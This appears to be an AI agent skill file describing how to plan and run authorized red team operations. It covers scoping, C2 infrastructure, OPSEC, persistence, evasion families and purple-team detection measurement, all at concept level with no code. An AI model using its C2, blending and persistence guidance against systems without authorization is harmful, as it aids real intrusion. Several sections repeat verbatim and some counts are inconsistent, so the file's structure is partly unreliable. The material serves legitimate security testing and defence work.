---
name: offensive-advanced-redteam
description: Plan and run authorized advanced red team operations across the full kill chain with resilient C2, strict OPSEC, and evidence-led reporting.
---
# Advanced Red Team Operations
Simulate a capable adversary end to end — from objective setting to controlled impact — so defenders can prove or improve detection and response.

## Overview
**Level:** <kbd>Advanced</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

Prerequisites & core concepts — read this before planning any operation in this file. The operator is assumed to already hold: (a) working fluency in Windows and Linux administration, Active Directory / Entra ID identity, and TCP/IP networking; (b) hands-on experience with at least one prior penetration test lifecycle end to end; (c) literacy in MITRE ATT&CK Enterprise tactics, techniques, and data sources; (d) familiarity with endpoint and network telemetry at the level of Sysmon, Windows Event Log, Zeek, and an EDR console; and (e) a written authorisation workflow. Core concepts that recur throughout this file: objective-based operations (the business effect is the test, techniques are only the vehicle), adversary emulation (replicating the logic and constraints of a named threat profile, not copying a headline tool), assumed breach (starting inside the perimeter to test detection depth), deconfliction (continuous separation of simulated activity from real incidents via a white cell), detection-aware pacing (controlling noise and tempo so detection measurement stays meaningful), and purple teaming (structured replay where red and blue tune detections together). If any prerequisite is missing, the correct action is a scoped penetration test or a purple exercise first — an advanced operation run without them produces theatre, not measurement.

> **The principle:** The value is not the number of hosts touched.

An advanced red team operation is not a vulnerability scan with louder tools. It is a bounded simulation of how a real adversary would pursue a defined business objective against people, process, and technology together. The value is the tested path: which controls fired, which stayed silent, and how long response actually took.

This skill covers operations that span multiple kill-chain stages and days
or weeks of elapsed time. It assumes the team already knows basic network,
endpoint, identity, and web testing. The focus here is orchestration:
choosing objectives, sequencing actions, building command and control that
survives scrutiny, preserving operational security, and converting activity
into findings a defender can act on.

Core principles:
- Objective first, technique second. Every action must serve the objective.
- Emulate behaviour, not headlines. Copy adversary logic, not just tooling.
- Stealth is a budget. Spend noise only where the objective requires it.
- Safety outranks realism. No action may create uncontrolled business harm.
- Evidence outranks anecdote. If it is not logged, it did not happen.
- Deconfliction is continuous. The control team can stop the operation at any time.

An operation succeeds when it answers three questions with proof:
1. Could an adversary reach the objective through this environment?
2. At which points could defenders have seen, stopped, or contained it?
3. What specific change most reduces that risk next time?

Advanced operations differ from routine penetration tests in four ways:
- Duration: they run long enough for defenders to detect patterns, not blips.
- Breadth: they cross network, endpoint, identity, cloud, and human layers.
- Adaptivity: operators change approach when a control blocks the first path.
- Measurement: detection and response times are first-class results.

## When to use
Use this skill when:
- Leadership wants a realistic test of detection and response, not a checklist.
- A prior penetration test found issues but did not test whether anyone notices.
- A new detection stack, SOC process, or incident playbook needs validation.
- A merger, cloud migration, or major architecture change reshaped the attack surface.
- Threat intelligence describes a specific adversary relevant to the organisation.
- The organisation claims crown-jewel protections that have never been challenged.
- Tabletop exercises keep ending in assumptions nobody has tested live.

Do not use this skill when:
- The request is a single-system vulnerability test with no detection goal.
- No written authorisation exists, or the authoriser does not own the systems.
- The environment is safety-critical and no controlled test window exists.
- Defenders have no capacity to observe or respond, so nothing would be learned.
- The goal is to embarrass a team rather than to improve a control.
- Legal, privacy, or labour constraints have not been reviewed for the tactics planned.

Good candidate objectives:
- Reach a defined data store and prove controlled read access to a sample record.
- Obtain the ability to move funds in a test workflow without executing a real transfer.
- Gain administrative control of a defined identity plane and hold it for a set period.
- Plant a marker in an isolated production-adjacent segment and remain undetected.
- Trigger and measure the full incident response process from first alert to containment.

Poor candidate objectives:
- "Get domain admin" with no business meaning attached to that access.
- "Test everything" with no priority, boundary, or success criterion.
- Any objective whose proof requires destroying data or stopping a real service.

## Authorization & scope
> [!CAUTION]
> **Authorization gate.** Record target, scope, and permission BEFORE any active step. No reconnaissance, scanning, phishing simulation, or infrastructure setup against the target begins until this section is complete and signed off.

Authorization record must contain:
- Legal name of the authorising organisation.
- Name, role, and contact for the authoriser.
- Name, role, and contact for the operation lead.
- Name and 24-hour contact for the control team / white cell.
- Written statement that the authoriser owns or may authorise testing of the targets.
- Start date, end date, and permitted hours of activity, with time zone.
- Rules for extending, pausing, or aborting the operation.

Scope record must contain:
- In-scope networks, address ranges, domains, cloud accounts, and tenants.
- In-scope identity providers, user populations, and device classes.
- In-scope applications, data stores, and business processes.
- Explicitly out-of-scope systems, networks, vendors, and data types.
- Third parties whose systems may be touched and their separate permissions.
- Permitted tactic categories and any prohibited tactic categories.
- Data handling rules: what may be viewed, copied, sampled, or must never be touched.
- Impact limits: no destructive actions, no real financial movement, no service outage.
- Emergency stop phrase and the channel on which it will be issued.
- Deconfliction procedure for real incidents occurring during the operation.

Scope questions to resolve in writing:
- Are social engineering simulations permitted, and against whom?
- Are physical access attempts permitted, and at which locations?
- Is persistence permitted, for how long, and on which system classes?
- May operators target executives, or are they a protected population?
- What happens if operators discover evidence of a real prior compromise?
- What happens if an action unexpectedly affects an out-of-scope system?
- Who decides whether a discovered critical weakness is exploited further or reported at once?

Abort conditions — stop immediately and contact the white cell if:
- A real incident is declared in the same environment.
- An action causes unexpected outage, data loss, or safety risk.
- Operators reach systems or data clearly outside the recorded scope.
- Law enforcement or a regulator becomes involved.
- A staff member shows genuine distress from a simulation.
- The white cell issues the emergency stop phrase for any reason.

## Workflow
### Phase 0 — Objective and threat model
1. Meet the sponsor and agree the business objective in one sentence.
2. Identify the crown jewels, decisions, or processes the objective represents.
3. Select an adversary profile whose motives match that objective.
4. Document that profile's typical access, movement, and collection behaviour.
5. Agree success criteria: what proof counts, and what proof is forbidden.
6. Agree failure criteria: what result counts as defenders succeeding.
7. Record assumptions about architecture, controls, and staffing to be tested.
8. Deliver a short operation concept for sponsor approval before building anything.

### Phase 1 — Planning and rules of engagement
9. Draft rules of engagement covering scope, timing, tactics, and limits.
10. Assign roles: lead, operators, infrastructure engineer, scribe, white cell liaison.
11. Build the communications plan: primary channel, fallback channel, check-in cadence.
12. Build the safety plan: rollback steps, cleanup steps, and abort triggers.
13. Build the evidence plan: what will be logged, where, and in whose custody.
14. Schedule deconfliction briefings with the white cell only — not with defenders at large.
15. Confirm legal and privacy review for any human-targeted simulation.
16. Freeze the plan version. Later changes are versioned amendments, not verbal edits.

### Phase 1A — Threat intelligence and adversary profile selection
| Step | Action | Output | Detection relevance |
|---|---|---|---|
| 1A.1 | Collect sector-relevant threat intelligence from ATT&CK Groups, vendor reporting, and ISAC sharing | Candidate group shortlist (3-5) | Prevents generic emulation nobody faces |
| 1A.2 | Score each candidate on motive fit, capability fit, and environment fit | Ranked profile with rationale | Documents why this adversary, not another |
| 1A.3 | Extract the profile's documented techniques into a draft ATT&CK Navigator layer | Technique candidate set with source citations | Every technique traceable to reporting |
| 1A.4 | Remove techniques that violate scope, safety, or data rules; record removals | Constrained technique set | Safety outranks fidelity, recorded explicitly |
| 1A.5 | Agree dwell, tempo, and noise characteristics of the real group (burst vs. low-and-slow) | Pacing profile | Sets detection-aware pacing baseline |
| 1A.6 | Brief sponsor on what the profile does NOT do, to bound expectations | Expectation note in concept doc | Prevents attribution-grade overclaiming |

### Phase 1B — Campaign planning mapped to ATT&CK
| Planning artefact | Contents | Owner | Review gate |
|---|---|---|---|
| Campaign plan | Objective, profile, phase sequence, decision points, fallback paths | Operation lead | Sponsor + white cell sign-off |
| ATT&CK coverage map | Planned technique per tactic, with detection hypothesis per technique | Lead + scribe | White cell checks measurability |
| Noise budget | Per-phase noise allowance (low / medium / high) with justification | Lead | Sponsor accepts residual risk |
| Branch plan | For each phase: continue / pivot / withdraw triggers | Lead | Frozen with plan version |
| Measurement plan | Which timestamps define MTTD / MTTR / dwell per phase | Lead + white cell | Agreed before window opens |
| Rollback plan | Per-system restoration steps rehearsed in lab | Infrastructure engineer | Lab proof attached |

Campaign design rules:
| Rule | Rationale | Failure if ignored |
|---|---|---|
| One primary path, two rehearsed branches | Real adversaries adapt; single-path plans collapse on first block | Operation ends at first working control |
| Every technique has a detection hypothesis written before execution | Converts activity into a testable prediction | Reporting becomes anecdote, not measurement |
| No technique without a cleanup entry created at planning time | Cleanup designed, not improvised | Leftover artefacts after close |
| Objective proof defined as minimum viable evidence | Prevents bulk collection creep | Data-handling breach |
| Decision points scheduled, not ad hoc | Preserves pacing and sponsor control | Tempo drifts into unrealistic speed |

### Phase 1C — Assumed-breach design (when applicable)
Assumed-breach operations start from a granted foothold to test internal detection depth. They do not prove initial-access resistance and must never be reported as if they do.
| Design choice | Options | Consequence to state in report |
|---|---|---|
| Starting position | Standard user workstation / server / cloud identity | Bounds which early-stage controls were untested |
| Starting privilege | Standard user / local admin / service identity | Determines escalation measurement validity |
| Starting knowledge | Black-box internal / partial map / full map | Affects discovery-phase realism |
| Time compression | Real-time dwell / compressed schedule disclosed | Compressed dwell understates low-and-slow detection |
| Notification | White cell only / SOC leadership informed | Informed SOC changes MTTD interpretation |

### Phase 1D — Detection-aware pacing
| Pacing control | Method | Measurement it protects |
|---|---|---|
| Inter-action delay matched to profile | Use profile's documented tempo, not operator convenience | Dwell-time realism |
| Business-hours alignment | Operate when the emulated user population is active | Identity-blending validity |
| Noise budgeting per phase | Louder actions clustered only where objective requires | Per-phase MTTD stays separable |
| Deliberate detection probes | One known-noisy action per phase as a calibration point | Distinguishes blind vs. slow detection |
| Pause-on-alert discipline | When white cell signals an alert fired, log and continue per branch plan, do not accelerate | Prevents unrealistic escalation tempo |
| Weekend / holiday rule | Only if profile is documented to operate then and scope permits | Avoids trivial out-of-hours detection artefacts |

### Phase 1A — Threat intelligence and adversary profile selection
| Step | Action | Output | Detection relevance |
|---|---|---|---|
| 1A.1 | Collect sector-relevant threat intelligence from ATT&CK Groups, vendor reporting, and ISAC sharing | Candidate group shortlist (3-5) | Prevents generic emulation nobody faces |
| 1A.2 | Score each candidate on motive fit, capability fit, and environment fit | Ranked profile with rationale | Documents why this adversary, not another |
| 1A.3 | Extract the profile's documented techniques into a draft ATT&CK Navigator layer | Technique candidate set with source citations | Every technique traceable to reporting |
| 1A.4 | Remove techniques that violate scope, safety, or data rules; record removals | Constrained technique set | Safety outranks fidelity, recorded explicitly |
| 1A.5 | Agree dwell, tempo, and noise characteristics of the real group (burst vs. low-and-slow) | Pacing profile | Sets detection-aware pacing baseline |
| 1A.6 | Brief sponsor on what the profile does NOT do, to bound expectations | Expectation note in concept doc | Prevents attribution-grade overclaiming |

### Phase 1B — Campaign planning mapped to ATT&CK
| Planning artefact | Contents | Owner | Review gate |
|---|---|---|---|
| Campaign plan | Objective, profile, phase sequence, decision points, fallback paths | Operation lead | Sponsor + white cell sign-off |
| ATT&CK coverage map | Planned technique per tactic, with detection hypothesis per technique | Lead + scribe | White cell checks measurability |
| Noise budget | Per-phase noise allowance (low / medium / high) with justification | Lead | Sponsor accepts residual risk |
| Branch plan | For each phase: continue / pivot / withdraw triggers | Lead | Frozen with plan version |
| Measurement plan | Which timestamps define MTTD / MTTR / dwell per phase | Lead + white cell | Agreed before window opens |
| Rollback plan | Per-system restoration steps rehearsed in lab | Infrastructure engineer | Lab proof attached |

Campaign design rules:
| Rule | Rationale | Failure if ignored |
|---|---|---|
| One primary path, two rehearsed branches | Real adversaries adapt; single-path plans collapse on first block | Operation ends at first working control |
| Every technique has a detection hypothesis written before execution | Converts activity into a testable prediction | Reporting becomes anecdote, not measurement |
| No technique without a cleanup entry created at planning time | Cleanup designed, not improvised | Leftover artefacts after close |
| Objective proof defined as minimum viable evidence | Prevents bulk collection creep | Data-handling breach |
| Decision points scheduled, not ad hoc | Preserves pacing and sponsor control | Tempo drifts into unrealistic speed |

### Phase 1C — Assumed-breach design (when applicable)
Assumed-breach operations start from a granted foothold to test internal detection depth. They do not prove initial-access resistance and must never be reported as if they do.
| Design choice | Options | Consequence to state in report |
|---|---|---|
| Starting position | Standard user workstation / server / cloud identity | Bounds which early-stage controls were untested |
| Starting privilege | Standard user / local admin / service identity | Determines escalation measurement validity |
| Starting knowledge | Black-box internal / partial map / full map | Affects discovery-phase realism |
| Time compression | Real-time dwell / compressed schedule disclosed | Compressed dwell understates low-and-slow detection |
| Notification | White cell only / SOC leadership informed | Informed SOC changes MTTD interpretation |

### Phase 1D — Detection-aware pacing
| Pacing control | Method | Measurement it protects |
|---|---|---|
| Inter-action delay matched to profile | Use profile's documented tempo, not operator convenience | Dwell-time realism |
| Business-hours alignment | Operate when the emulated user population is active | Identity-blending validity |
| Noise budgeting per phase | Louder actions clustered only where objective requires | Per-phase MTTD stays separable |
| Deliberate detection probes | One known-noisy action per phase as a calibration point | Distinguishes blind vs. slow detection |
| Pause-on-alert discipline | When white cell signals an alert fired, log and continue per branch plan, do not accelerate | Prevents unrealistic escalation tempo |
| Weekend / holiday rule | Only if profile is documented to operate then and scope permits | Avoids trivial out-of-hours detection artefacts |

### Phase 2 — Infrastructure preparation
17. Design command and control in layers: long-haul, short-haul, and fallback.
18. Separate infrastructure by function so one burn does not burn everything.
19. Prepare redirectors so backend servers are never exposed directly.
20. Configure logging on every infrastructure component the team controls.
21. Test the full chain in a lab that mirrors target egress rules.
22. Prepare payload delivery variants matched to the planned access methods.
23. Prepare cleanup tooling and verify it in the lab before deployment.
24. Record infrastructure inventory in the operation log for later teardown proof.

### Phase 3 — Reconnaissance
25. Collect passive information from public sources without touching the target.
26. Map the external surface: domains, services, cloud exposure, and suppliers.
27. Map the human surface: roles, naming patterns, and public contact routes.
28. Identify likely initial access paths ranked by realism and by noise.
29. Validate passive findings carefully; stale data is the norm, not the exception.
30. Record every reconnaissance source and timestamp in the evidence log.
31. Avoid active probing until the operation window opens, unless explicitly permitted.

### Phase 4 — Initial access
32. Select the access method that best matches the adversary profile.
33. Prepare the lure, exploit path, or credential approach in the lab first.
34. Deliver through the approved channel and within the approved window.
35. On first foothold, stabilise: confirm host identity, user context, and egress.
36. Take the minimum host snapshot needed for evidence, then pause and assess.
37. Decide: continue, pivot to a quieter method, or withdraw and retry later.
38. Log time-to-foothold precisely; defenders' clocks will be compared to it.

### Phase 5 — Establishment and internal discovery
39. Establish a resilient foothold proportionate to the objective, nothing more.
40. Enumerate the local host: identity context, privileges, protections, and tooling present.
41. Enumerate reachable network segments and naming services passively first.
42. Identify where the objective lives and which identities can reach it.
43. Build an internal map from observed facts, marking unknowns explicitly.
44. Prefer living-off-the-land discovery early; custom tooling raises detection surface.
45. Reassess OPSEC after discovery: what did these actions look like to a defender?

### Phase 6 — Privilege escalation and lateral movement
46. Choose escalation paths that match the profile and the control gaps observed.
47. Test each escalation on one host before reusing it anywhere else.
48. Move laterally in small steps, validating access and logging each hop.
49. Separate movement credentials from collection credentials where possible.
50. Avoid touching every reachable host; breadth without purpose is just noise.
51. Track a live path diagram: nodes, edges, credentials, and timestamps.
52. If a path stalls, record why — a working control is a finding, not a failure.

### Phase 7 — Persistence (only if in scope)
53. Select persistence matched to the dwell time the objective requires.
54. Use the least intrusive mechanism that survives the expected reboot or rotation.
55. Register every persistence mechanism in a dedicated cleanup register at creation time.
56. Test persistence recovery once, in a controlled way, and log the result.
57. Never leave persistence whose removal steps have not been rehearsed.
58. Set an expiry: persistence is removed at operation end or earlier, without exception.

### Phase 8 — Objective execution
59. Approach the objective through the path built in earlier phases.
60. Execute the minimum action that proves the objective — sample, marker, screenshot.
61. Do not copy bulk data. Prove access with the smallest defensible sample.
62. Record exact timestamps, identities used, and systems touched at the objective.
63. Notify the white cell through the agreed channel as soon as proof is secured.
64. Freeze further action at the objective unless the sponsor pre-approved extension.

### Phase 9 — Controlled exfiltration simulation (only if in scope)
65. Use a benign marker file or synthetic data set created for the operation.
66. Move it through the planned egress channel at realistic, throttled pace.
67. Measure whether egress controls alert, block, or silently allow the transfer.
68. Stop at the agreed volume. The channel is proven; bulk transfer proves nothing more.
69. Delete simulated exfiltrated material from team infrastructure after reporting.

### Phase 10 — Cleanup, handover, and reporting
70. Remove persistence, accounts, tools, and artefacts using the cleanup register.
71. Verify cleanup host by host with the white cell, not by assumption.
72. Tear down infrastructure in reverse order of sensitivity.
73. Preserve the operation log, evidence store, and path diagram for reporting.
74. Brief defenders with timestamps so they can correlate against their own telemetry.
75. Deliver findings as Evidence -> Finding -> Path, with remediation owners proposed.
76. Run a joint lessons-learned session and agree retest criteria and timing.

### Phase 11 — Purple-team handoff and replay
77. Freeze the red timeline and export the technique list with ATT&CK IDs before any joint session.
78. In the joint session, replay each technique in order while defenders watch live telemetry.
79. For each technique record the purple outcome: detected live / detected on replay / still blind.
80. Tune one detection per blind technique during the session; re-run the identical technique immediately.
81. Record the tuned detection's false-positive behaviour against the benign baseline workload.
82. Agree which tuned detections enter production, which enter hunt-only mode, and their review dates.
83. Document techniques deliberately not replayed (safety or scope) and the compensating hunt proposed.

| Purple replay record field | Example content (illustrative) |
|---|---|
| Technique | Valid Accounts (T1078) — cloud console logon |
| Red timestamp | Operation day 3, 10:14 (operation time zone) |
| Blue live result | No alert; log present in IdP audit |
| Replay result | Alert fires after correlation rule enabled |
| Tuned analytic | Impossible-travel + first-seen ASN correlation |
| Retest outcome | Detected in 4 minutes on re-run |
| Residual gap | Service-principal logons still unalerted; hunt created |

### Phase 12 — Measurement and reporting of detection outcomes
84. Compute per-phase MTTD: first defender-visible event timestamp minus first operator action timestamp for that phase.
85. Compute per-phase MTTR / MTTC: containment action timestamp minus detection timestamp, using defender records only.
86. Separate three outcome classes for every step: prevented, detected-and-acted, detected-but-not-acted, not detected.
87. Report dwell time per segment, not only total dwell; a single total hides where detection failed.
88. Report detection source per step: which telemetry or human report first surfaced it.
89. Report near-misses: events logged but never alerted or triaged — these are tuning findings, not tooling failures.
90. Attach the measurement table to the report; narrative without the table is not accepted.

| Metric | Definition | Source of truth | Common distortion to avoid |
|---|---|---|---|
| MTTD per phase | Detection time minus phase start | Defender SIEM / ticketing timestamps | Using operator log as detection time |
| MTTC per phase | Containment time minus detection time | IR ticket / EDR isolation record | Counting alert acknowledgement as containment |
| Dwell time | Objective time minus initial access time | Correlated red + blue timeline | Excluding weekends the SOC was unstaffed without noting it |
| Detection coverage | Techniques detected / techniques executed | Purple replay record | Counting log presence as detection |
| Alert fidelity | True operation alerts / total alerts in window | SOC triage records | Ignoring alerts closed as benign |
| Escalation latency | Time from first alert to incident declaration | IR records | Backdating declaration to first alert |

### Worked walkthrough — Emulation and detection: valid-account path to a finance data store (lab-to-live pattern)
This walkthrough is a complete, bounded example of how one objective is planned, executed, measured, and replayed. It is illustrative of method; host names and times are synthetic lab values.

| Step | Operator action (concept level) | ATT&CK | Telemetry defenders should see | Analytic idea | Purple outcome (illustrative) |
|---|---|---|---|---|---|
| 1 | White cell grants assumed-breach foothold: standard user on workstation WS-LAB-04 | — (starting position) | Logon Type 10 / IdP sign-in, host inventory | Baseline: new logon session for dormant workstation | N/A — starting condition |
| 2 | Passive internal discovery: directory queries for finance group membership and share names, throttled over 40 minutes | Discovery T1087.002, T1135 | LDAP query volume from workstation, DC event 4661 / directory access where audited | Workstation LDAP query rate > baseline for role; first-seen share enumeration | Logged, not alerted — hunt created |
| 3 | Authenticate to file server with granted user (no privilege escalation attempted) | Valid Accounts T1078.002 | SMB logon 4624 Type 3, share access 5140 | First-seen user-to-server pairing for finance share | Logged, not alerted |
| 4 | Open the designated marker record only; photograph proof with host + clock in frame | Collection T1005 | File access 4663 on marker object where SACL set | Single-object access by non-finance user outside change window | Alerted via DLP canary rule in 11 min |
| 5 | Stage marker copy in workstation temp folder; no exfiltration (out of scope for this objective) | Collection T1074.001 | FileCreate (Sysmon 11) in temp path | Finance-marked file appearing on non-finance host | Not detected — memory / file hunt proposed |
| 6 | White cell declares objective proven; operators freeze, begin cleanup per register | — | Cleanup actions logged | — | Objective met; MTTD (step 4) 11 min, steps 2-3 blind |

Lessons the walkthrough is designed to surface:
- Identity and share-access logging existed but no correlation analytic joined them; the fix is a correlation rule, not a new sensor.
- The canary / DLP control was the only alerting control — single-point detection is a finding even when it fires.
- Discovery throttling did not defeat logging; it defeated only volume-based alerting, which is why behaviour-based baselining is recommended.
- The purple replay re-ran step 2 with the new LDAP baseline analytic enabled and it alerted in 6 minutes, proving the tuning closed that specific gap.

### Phase 11 — Purple-team handoff and replay
77. Freeze the red timeline and export the technique list with ATT&CK IDs before any joint session.
78. In the joint session, replay each technique in order while defenders watch live telemetry.
79. For each technique record the purple outcome: detected live / detected on replay / still blind.
80. Tune one detection per blind technique during the session; re-run the identical technique immediately.
81. Record the tuned detection's false-positive behaviour against the benign baseline workload.
82. Agree which tuned detections enter production, which enter hunt-only mode, and their review dates.
83. Document techniques deliberately not replayed (safety or scope) and the compensating hunt proposed.

| Purple replay record field | Example content (illustrative) |
|---|---|
| Technique | Valid Accounts (T1078) — cloud console logon |
| Red timestamp | Operation day 3, 10:14 (operation time zone) |
| Blue live result | No alert; log present in IdP audit |
| Replay result | Alert fires after correlation rule enabled |
| Tuned analytic | Impossible-travel + first-seen ASN correlation |
| Retest outcome | Detected in 4 minutes on re-run |
| Residual gap | Service-principal logons still unalerted; hunt created |

### Phase 12 — Measurement and reporting of detection outcomes
84. Compute per-phase MTTD: first defender-visible event timestamp minus first operator action timestamp for that phase.
85. Compute per-phase MTTR / MTTC: containment action timestamp minus detection timestamp, using defender records only.
86. Separate three outcome classes for every step: prevented, detected-and-acted, detected-but-not-acted, not detected.
87. Report dwell time per segment, not only total dwell; a single total hides where detection failed.
88. Report detection source per step: which telemetry or human report first surfaced it.
89. Report near-misses: events logged but never alerted or triaged — these are tuning findings, not tooling failures.
90. Attach the measurement table to the report; narrative without the table is not accepted.

| Metric | Definition | Source of truth | Common distortion to avoid |
|---|---|---|---|
| MTTD per phase | Detection time minus phase start | Defender SIEM / ticketing timestamps | Using operator log as detection time |
| MTTC per phase | Containment time minus detection time | IR ticket / EDR isolation record | Counting alert acknowledgement as containment |
| Dwell time | Objective time minus initial access time | Correlated red + blue timeline | Excluding weekends the SOC was unstaffed without noting it |
| Detection coverage | Techniques detected / techniques executed | Purple replay record | Counting log presence as detection |
| Alert fidelity | True operation alerts / total alerts in window | SOC triage records | Ignoring alerts closed as benign |
| Escalation latency | Time from first alert to incident declaration | IR records | Backdating declaration to first alert |

### Worked walkthrough — Emulation and detection: valid-account path to a finance data store (lab-to-live pattern)
This walkthrough is a complete, bounded example of how one objective is planned, executed, measured, and replayed. It is illustrative of method; host names and times are synthetic lab values.

| Step | Operator action (concept level) | ATT&CK | Telemetry defenders should see | Analytic idea | Purple outcome (illustrative) |
|---|---|---|---|---|---|
| 1 | White cell grants assumed-breach foothold: standard user on workstation WS-LAB-04 | — (starting position) | Logon Type 10 / IdP sign-in, host inventory | Baseline: new logon session for dormant workstation | N/A — starting condition |
| 2 | Passive internal discovery: directory queries for finance group membership and share names, throttled over 40 minutes | Discovery T1087.002, T1135 | LDAP query volume from workstation, DC event 4661 / directory access where audited | Workstation LDAP query rate > baseline for role; first-seen share enumeration | Logged, not alerted — hunt created |
| 3 | Authenticate to file server with granted user (no privilege escalation attempted) | Valid Accounts T1078.002 | SMB logon 4624 Type 3, share access 5140 | First-seen user-to-server pairing for finance share | Logged, not alerted |
| 4 | Open the designated marker record only; photograph proof with host + clock in frame | Collection T1005 | File access 4663 on marker object where SACL set | Single-object access by non-finance user outside change window | Alerted via DLP canary rule in 11 min |
| 5 | Stage marker copy in workstation temp folder; no exfiltration (out of scope for this objective) | Collection T1074.001 | FileCreate (Sysmon 11) in temp path | Finance-marked file appearing on non-finance host | Not detected — memory / file hunt proposed |
| 6 | White cell declares objective proven; operators freeze, begin cleanup per register | — | Cleanup actions logged | — | Objective met; MTTD (step 4) 11 min, steps 2-3 blind |

Lessons the walkthrough is designed to surface:
- Identity and share-access logging existed but no correlation analytic joined them; the fix is a correlation rule, not a new sensor.
- The canary / DLP control was the only alerting control — single-point detection is a finding even when it fires.
- Discovery throttling did not defeat logging; it defeated only volume-based alerting, which is why behaviour-based baselining is recommended.
- The purple replay re-ran step 2 with the new LDAP baseline analytic enabled and it alerted in 6 minutes, proving the tuning closed that specific gap.

## Techniques
Techniques are described at family level. Selection always follows the
adversary profile, the scope, and the noise budget for that phase.

### Kill chain technique families
| Stage | Technique family | Purpose | Typical noise | Primary detection surface |
|---|---|---|---|---|
| Recon | Public records and certificate mining | Map external surface passively | None on target | None; source-side only |
| Recon | Public code and document leakage review | Find exposed names and architecture hints | None on target | None; source-side only |
| Access | Spear phishing with staged payload | Gain first user-context foothold | Medium | Mail gateway, user report, endpoint |
| Access | External service exploitation | Foothold via exposed application flaw | Medium-high | WAF, application logs, EDR |
| Access | Valid account use from external login | Foothold via legitimate authentication | Low | IdP anomaly, impossible travel |
| Access | Supply-chain or supplier access path | Enter via trusted third-party route | Low-medium | Vendor account monitoring |
| Establish | Living-off-the-land execution | Run actions with signed native tools | Low | Command-line and script logging |
| Establish | Scheduled or service-based execution | Survive reboot within scope limits | Low | Autorun and service creation logs |
| Escalate | Misconfigured privilege assignment | Gain higher local or domain privilege | Low | Identity and privilege change logs |
| Escalate | Credential material reuse | Use already-present credential artefacts | Medium | LSASS-access and auth anomaly logs |
| Move | Remote management protocol movement | Hop using built-in admin channels | Medium | Network flows, logon type logs |
| Move | File share and deployment mechanism abuse | Hop via trusted distribution paths | Medium | Share access, deployment logs |
| Persist | Account creation or modification | Long-term identity-based return path | Medium | Directory change auditing |
| Persist | Startup and logon mechanism registration | Host-based return after reboot | Low-medium | Autorun monitoring, EDR |
| Collect | Local discovery and staged collection | Gather objective data in one place | Medium | File access auditing, DLP |
| Exfiltrate | Egress over approved business channel | Blend with legitimate traffic patterns | Low | Proxy, CASB, egress DLP |
| Impact | Marker placement / controlled proof | Prove objective without real harm | Low | File integrity, application audit |

### C2 infrastructure design
| Layer | Role | Design rule | Burn response |
|---|---|---|---|
| Long-haul channel | Rare, patient check-in for strategic control | Very low frequency, high jitter | Fall back to secondary domain set |
| Short-haul channel | Interactive tasking during active work | Used only inside approved windows | Retire and rebuild, never reuse |
| Redirector | Fronts backend, filters non-target traffic | Only expected paths and methods pass | Replace address; backend stays hidden |
| Backend server | Tasking, logging, evidence intake | No direct exposure, strict access control | Isolate, snapshot, rebuild from inventory |
| Fallback channel | Recovery if primary channels are blocked | Dormant until activated by operator | Treat activation itself as a log event |
| Staging host | Holds tools separate from C2 backend | One-way delivery where possible | Wipe and decommission after use |

C2 channel selection criteria:
| Criterion | Question to answer | Why it matters |
|---|---|---|
| Egress fit | Does the target allow this protocol and destination type out? | A channel that cannot leave is useless |
| Blend | Does the traffic resemble normal business traffic there? | Odd patterns are the first detection |
| Resilience | Does control survive one node being blocked? | Single points of failure end operations |
| Latency | Is responsiveness enough for the task at hand? | Interactive work and patient work differ |
| Logging | Can the team log every task and result reliably? | Evidence quality depends on it |
| Cost of burn | What is lost if defenders identify this channel? | Protect the backend and the objective |

### OPSEC discipline
| Area | Practice | Failure it prevents |
|---|---|---|
| Timing | Work inside agreed windows, vary patterns within them | Predictable schedules defenders pre-empt |
| Tooling | Prefer native tools; introduce custom tools late and rarely | Signature-based detection on first use |
| Accounts | Separate accounts per function; never reuse personal accounts | One compromise mapping the whole team |
| Infrastructure | Compartment by phase and by sensitivity | One burn exposing every asset |
| Data | Minimise collection; encrypt evidence at rest and in transit | Accidental exposure of target data |
| Communications | Team chatter never on target systems or target channels | Operation details leaking to defenders early |
| Artefacts | Track every file, account, and change in the cleanup register | Leftover access after the operation ends |
| Behaviour | Act like the emulated profile, not like a tester in a hurry | Unrealistic speed giving the simulation away |

OPSEC review questions, asked at every phase change:
- What is the loudest action taken so far, and was it necessary?
- What would a defender reviewing only logs conclude right now?
- Which single artefact, if found, reveals the most about the operation?
- Is the current pace realistic for the profile being emulated?
- What is the withdrawal plan from the current position?

### Persistence selection
| Mechanism class | Dwell fit | Visibility | Cleanup complexity |
|---|---|---|---|
| Identity-based (account or token) | Long | Directory-audited, high if monitored | Low — disable and remove |
| Logon / startup registration | Medium | Autorun telemetry, commonly hunted | Low — remove entry, verify |
| Service or scheduled execution | Medium-long | Service creation events, hunted | Medium — stop, remove, verify |
| Application-level (add-in, rule, webhook) | Long | App audit logs, often overlooked | Medium — owner-assisted removal |
| Firmware or boot-level | Out of scope by default | Very high risk, rarely justified | High — exclude unless explicitly approved |

### Defence evasion awareness (assessment level)
Operators must understand evasion families only to plan realistic paths
and to tell defenders what to hunt. Detail belongs in dedicated skills.
- Log awareness: know which actions create which records before acting.
- Timing evasion: spreading actions so single-event alerting misses the pattern.
- Channel blending: using protocols and destinations the business already uses.
- Identity blending: operating as a plausible user for that host and hour.
- Artefact hygiene: reducing leftover tooling, without tampering with evidence systems.
Tampering with logs, disabling security tooling, or destroying evidence is
prohibited unless the scope explicitly authorises a named test of that control,
with the white cell observing in real time.

### Full ATT&CK tactic map for campaign planning
Every campaign plan maps each intended action to exactly one primary tactic below. Secondary tactic tags are allowed for reporting but the primary tag drives the per-phase MTTD bucket.

| Tactic | ID | Campaign question it answers | Representative technique families (concept level) | Primary telemetry families |
|---|---|---|---|---|
| Reconnaissance | TA0043 | What can be learned without touching the target? | Gather Victim Identity Information T1589, Search Open Websites T1593, Active Scanning T1595 (only when permitted) | Source-side only for passive; WAF / edge logs for active |
| Resource Development | TA0042 | What infrastructure and capabilities must exist first? | Acquire Infrastructure T1583, Establish Accounts T1585, Obtain Capabilities T1588 | Registrar / provider logs (operator-side), defender TI feeds |
| Initial Access | TA0001 | How does the first foothold arrive? | Phishing T1566, Valid Accounts T1078, Exploit Public-Facing Application T1190, Supply Chain Compromise T1195 | Mail gateway, IdP, WAF, EDR process creation |
| Execution | TA0002 | How does code or a command run? | Command and Scripting Interpreter T1059, User Execution T1204, Scheduled Task/Job T1053 | Sysmon 1, PowerShell 4104, EDR script telemetry |
| Persistence | TA0003 | How is access retained across reboot / rotation? | Scheduled Task T1053.005, Registry Run Keys T1547.001, Create Account T1136, Office Application Startup T1137 | Sysmon 12-14, Security 4698 / 4720, autoruns diff |
